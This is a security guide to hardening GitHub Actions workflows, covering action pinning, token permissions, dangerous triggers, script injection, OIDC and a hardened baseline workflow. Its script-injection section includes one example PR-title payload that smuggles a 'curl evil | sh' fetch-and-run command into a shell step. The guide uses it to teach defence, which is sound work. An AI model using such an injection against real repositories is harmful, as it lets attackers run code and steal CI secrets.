# CI hardening for GitHub Actions

Last verified: 2026-11-29. zizmor audit names from the zizmor docs.

## Contents
- What went wrong in March 2025
- Pin everything that runs
- Permissions: read by default, write per job
- Dangerous triggers
- Script injection
- Credentials: OIDC, not stored keys
- Checkout, caches and artifacts
- Runners
- Lint the workflows
- A hardened baseline

## What went wrong in March 2025
`tj-actions/changed-files`, used by tens of thousands of repositories, was compromised: the attacker moved its existing
version tags to a malicious commit that dumped the runner's memory, including secrets, into the workflow log (CVE-2025-30066).
Public repositories' logs are public. Every workflow that referenced the action by tag ran the payload on its next run;
workflows pinned to a commit SHA did not. The compromise was itself traced to another action (`reviewdog/action-setup`,
CVE-2025-30154). Actions are dependencies with your secrets in reach, and get the same treatment as packages.

## Pin everything that runs
- Third-party actions by full 40-character commit SHA, with the version as a comment:
  `uses: actions/setup-python@<sha> # v5.x.y`. Short SHAs and tags are mutable or ambiguous.
- Let Dependabot (`package-ecosystem: github-actions`) or Renovate update the SHAs; they keep the comment in sync.
- Container images in `container:`, `services:` and `docker run` by digest (`image@sha256:...`).
- Tools installed in steps (`curl | sh`, `pip install tool`) by version and checksum, or from the project's lockfile (DEP-5).
- Organisation policy can require SHA pinning and block specific actions (GitHub, August 2025). Turn it on.

## Permissions: read by default, write per job
```yaml
permissions: {}            # or { contents: read } at the top level
jobs:
  test:
    permissions: { contents: read }
  release:
    permissions: { contents: write, id-token: write, attestations: write }
```
- Set the organisation and repository default for `GITHUB_TOKEN` to read-only.
- Grant write scopes to the one job that needs them. A test job never needs write access.
- Avoid personal access tokens in workflows; use the job token or a GitHub App token scoped to one repository.

## Dangerous triggers
- **`pull_request_target`** runs in the base repository's context with secrets and a write-capable token, even for PRs
  from forks. Checking out and running the PR's code there (`ref: ${{ github.event.pull_request.head.sha }}`, then
  `npm install`, `make`, `pytest`, a build script) gives the fork author your secrets. Use `pull_request` for anything
  that runs PR code. Use `pull_request_target` only for metadata tasks (labelling, comments) that never check out or
  execute PR content.
- **`workflow_run`** chained from a `pull_request` workflow has the same problem when it downloads and executes the
  first workflow's artifacts. Treat those artifacts as untrusted data: never execute them, and validate before use.
- **`issue_comment`** triggers ("/deploy" bots) need an explicit check of the commenter's permission level, not their
  username.

## Script injection
`${{ }}` expressions are substituted into the script text before the shell runs. An attacker-controlled value (PR title,
branch name, issue body, commit message) becomes code.
```yaml
- run: echo "Title: ${{ github.event.pull_request.title }}"     # Bad: `"; curl evil | sh; "` runs
- env: { TITLE: "${{ github.event.pull_request.title }}" }
  run: echo "Title: $TITLE"                                       # Good: passed as data
```
The same applies to `actions/github-script` inputs and to values written to `$GITHUB_ENV` or `$GITHUB_OUTPUT`.

## Credentials: OIDC, not stored keys
- Cloud access from CI via OIDC federation (`id-token: write` plus the cloud's role trust policy scoped to the repository,
  branch and environment). No stored cloud access keys.
- Package publishing via Trusted Publishing (PyPI, nuget.org). No `PYPI_TOKEN` or `NUGET_API_KEY` secrets.
- Production secrets behind a GitHub Environment with required reviewers and a branch restriction, so a workflow on a
  feature branch can't read them.
- Never `echo` a secret, even masked; masking misses transformed values (base64, substrings).

## Checkout, caches and artifacts
- `actions/checkout` with `persist-credentials: false` unless a later step pushes. Otherwise the token stays in
  `.git/config` and ends up in uploaded artifacts.
- Caches are shared across workflows on the same branch scope; a PR workflow that writes a cache later restored by a
  release workflow is a poisoning path. Don't restore caches in release jobs, or key them so PR jobs can't write them.
- Upload only the files you mean to; `path: .` uploads `.git` and anything secret-bearing in the workspace.

## Runners
- Never attach self-hosted runners to public repositories: any fork PR can run code on them.
- Prefer ephemeral (single-job) runners for self-hosted setups, so one job can't leave something behind for the next.
- Consider egress monitoring or blocking on runners (for example StepSecurity Harden-Runner), which is how the March
  2025 compromise was first detected.

## Lint the workflows
```bash
uvx zizmor .github/workflows/        # or pin it in the dev group and `uv run zizmor`
```
Audits that map to this page: `unpinned-uses`, `unpinned-images`, `excessive-permissions`, `dangerous-triggers`,
`dangerous-checkout`, `template-injection`, `artipacked` (persisted credentials), `cache-poisoning`,
`secrets-inherit`, `overprovisioned-secrets`, `self-hosted-runner`, `use-trusted-publishing`, `dependabot-cooldown`,
`known-vulnerable-actions`, `impostor-commit`. OpenSSF Scorecard's `Dangerous-Workflow`, `Pinned-Dependencies` and
`Token-Permissions` checks cover the same ground at repository level.

## A hardened baseline
```yaml
name: ci
on:
  pull_request:
  push:
    branches: [main]
permissions: { contents: read }
concurrency: { group: "ci-${{ github.ref }}", cancel-in-progress: true }
jobs:
  test:
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - uses: actions/checkout@<sha>        # v4.x.y
        with: { persist-credentials: false }
      - uses: astral-sh/setup-uv@<sha>      # vX.Y.Z
      - run: uv sync --locked
      - run: uv run ruff check . && uv run ruff format --check .
      - run: uv run pyright
      - run: uv run pytest
      - run: |
          uv export --format requirements.txt --frozen --no-emit-project --no-emit-workspace --output-file "$RUNNER_TEMP/req.txt"
          uvx pip-audit@2.10.1 -r "$RUNNER_TEMP/req.txt" --disable-pip --strict
```
Replace `<sha>` with the real commit SHA of the release you reviewed; never commit the placeholder.

## Sources
- GitHub, "Security hardening for GitHub Actions": https://docs.github.com/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions
- GitHub Security Lab, "Keeping your GitHub Actions and workflows secure: Preventing pwn requests": https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/
- CISA alert, CVE-2025-30066 and CVE-2025-30154: https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction
- Wiz, tj-actions/changed-files analysis: https://www.wiz.io/blog/github-action-tj-actions-changed-files-supply-chain-attack-cve-2025-30066
- GitHub changelog, SHA pinning and blocking policy (15 Aug 2025): https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/
- zizmor audits: https://docs.zizmor.sh/audits/
- OpenSSF Scorecard checks: https://github.com/ossf/scorecard/blob/main/docs/checks.md
